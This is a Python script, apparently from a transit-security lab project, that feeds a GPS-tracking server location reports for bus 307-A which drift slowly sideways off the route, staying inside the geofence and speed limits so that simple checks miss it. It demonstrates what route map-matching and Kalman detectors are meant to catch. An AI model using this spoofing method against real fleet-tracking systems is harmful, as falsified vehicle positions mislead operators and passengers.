#!/usr/bin/env python3
"""Advanced attack - stealth trajectory drift (compromised authenticated client).

Instead of an obvious 850 km/h teleport, this attack *slowly* walks a legitimate
bus sideways off its real route. Every single report:

  * carries a valid API token and HMAC signature (the device is compromised),
  * stays inside the Taipei geofence,
  * reports a speed well under the 90 km/h urban limit,
  * moves only a small, plausible distance since the previous report.

So the naive defenses (token, geofence, speed cap) see nothing wrong — yet after a
minute the bus is hundreds of metres off the road. Only the route map-matching and
the Kalman physics detector notice the accumulating cross-track error.

    python attacks/stealth_drift.py --steps 25 --step-m 12 --dt 1.0
"""

from __future__ import annotations

import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from _client import AttackClient, base_arg_parser  # noqa: E402

from cybertransit.geo import (  # noqa: E402
    bearing_deg,
    destination_point,
    distance_to_polyline_m,
    haversine_m,
    point_at_distance,
)
from cybertransit.state import RouteModel  # noqa: E402

TARGET_BUS = "307-A"


def run(server: str | None, steps: int, step_m: float, dt: float, along_m: float) -> None:
    route = RouteModel.from_file()
    poly = route.polyline
    atk = AttackClient(server, authenticated=True)

    # Start on the route, a little past the first stop.
    start_offset = route.stops[1].offset_m
    prev = point_at_distance(poly, start_offset)

    print(f"[*] stealth drift on {TARGET_BUS}: {steps} steps, "
          f"{step_m} m perpendicular + {along_m} m along per {dt}s step\n")
    print(f"    {'step':>4} {'off-route m':>11} {'report km/h':>11} {'HTTP':>5}")

    offset = start_offset
    last_accept_offroute = 0.0
    try:
        for i in range(1, steps + 1):
            offset += along_m
            # route tangent at this offset (use the on-route points, not the drifted
            # ones, so the perpendicular direction stays stable)
            on_route = point_at_distance(poly, offset)
            ahead = point_at_distance(poly, offset + 5.0)
            heading = bearing_deg(on_route, ahead)
            # push perpendicular to travel by a steadily growing amount
            drift = destination_point(on_route, (heading + 90) % 360, step_m * i)

            # reported speed = actual displacement since last report / dt
            disp = haversine_m(prev, drift)
            speed_kmh = round(disp / dt * 3.6, 1)
            offroute = distance_to_polyline_m(drift, poly)

            r = atk.send(
                {
                    "bus_id": TARGET_BUS,
                    "lat": round(drift[0], 6),
                    "lon": round(drift[1], 6),
                    "speed_kmh": speed_kmh,
                    "status": "in_service",
                    "timestamp": None,
                }
            )
            flag = "" if r.status_code < 400 else "  <-- blocked"
            print(f"    {i:>4} {offroute:>11.1f} {speed_kmh:>11.1f} {r.status_code:>5}{flag}")
            if r.status_code < 400:
                last_accept_offroute = offroute
            prev = drift
            time.sleep(dt)

        print(f"\n[*] last accepted report sat {last_accept_offroute:.0f} m off the route "
              f"(max reported speed stayed under the 90 km/h limit the whole time)")
    finally:
        atk.close()


def main() -> None:
    p = base_arg_parser(__doc__ or "stealth trajectory drift")
    p.add_argument("--steps", type=int, default=25)
    p.add_argument("--step-m", type=float, default=12.0, dest="step_m")
    p.add_argument("--along-m", type=float, default=10.0, dest="along_m")
    p.add_argument("--dt", type=float, default=1.0)
    args = p.parse_args()
    run(args.server, args.steps, args.step_m, args.dt, args.along_m)


if __name__ == "__main__":
    main()
